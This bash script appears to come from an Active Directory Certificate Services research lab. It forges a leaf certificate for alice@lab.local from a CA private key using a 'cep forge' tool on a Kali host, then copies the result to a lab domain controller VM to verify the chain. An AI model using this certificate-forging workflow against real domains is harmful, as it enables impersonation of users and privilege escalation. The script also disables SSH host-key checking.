#!/usr/bin/env bash
# h1-forge.sh - forge a leaf from a given H1 CA pfx and verify the chain on DC01.
#   ./w3b9/h1-forge.sh <ca-label> <eku-oid> <leaf-label>
# ca-label is a file /tmp/h1b/<ca-label>.pfx produced by h1-minimal.sh.
set -uo pipefail
cd "$(dirname "$0")/.."
source ./00-lab-vars.sh
EV="../evidence/04-hypotheses/h1/minimal"
mkdir -p "$EV"
ASKPASS=/tmp/adcs-lab/askpass.sh
ssh_k() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR kali@10.0.1.154 "$@" 2>&1; }
CA="$1"; EKU="$2"; LEAF="$3"

echo "########## forge: CA=$CA eku=$EKU leaf=$LEAF ##########"
ssh_k "cd /tmp/h1b && export PATH=/home/labuser/cep/bin:\$PATH && cep forge -ca-pfx '$CA.pfx' -upn alice@lab.local -eku $EKU -crl 'ldap:///' -out '$LEAF.pfx' 2>&1 | tail -6; openssl pkcs12 -in '$LEAF.pfx' -nokeys -passin pass: 2>/dev/null | openssl x509 -outform DER -out '$LEAF.cer'; openssl pkcs12 -in '$CA.pfx' -nokeys -passin pass: 2>/dev/null | openssl x509 -outform DER -out '$CA-ca.cer'; echo '--- leaf ---'; openssl x509 -in '$LEAF.cer' -inform DER -noout -text | grep -E 'Issuer:|Subject:|Basic Constraints|CA:|Key Usage|Certificate Sign|Extended Key|TLS Web|Code Signing|Any Purpose|Authority Information|CRL Distribution' | head -14"

for f in "$LEAF.cer" "$CA-ca.cer"; do
    b64=$(ssh_k "base64 -w0 /tmp/h1b/$f")
    echo "$b64" | base64 -d > "$STAGING_LINUX/$f"
    "$VBM" guestcontrol ESC-DC01 copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "${STAGING_WIN}\\$f" "C:\\lab\\$f" >/dev/null 2>&1
done
./w3e/gc.sh ESC-DC01 w3b9/ps/h1-03-verify.ps1 -Leaf "C:\\lab\\$LEAF.cer" -Ca "C:\\lab\\$CA-ca.cer" 2>&1 | tail -40
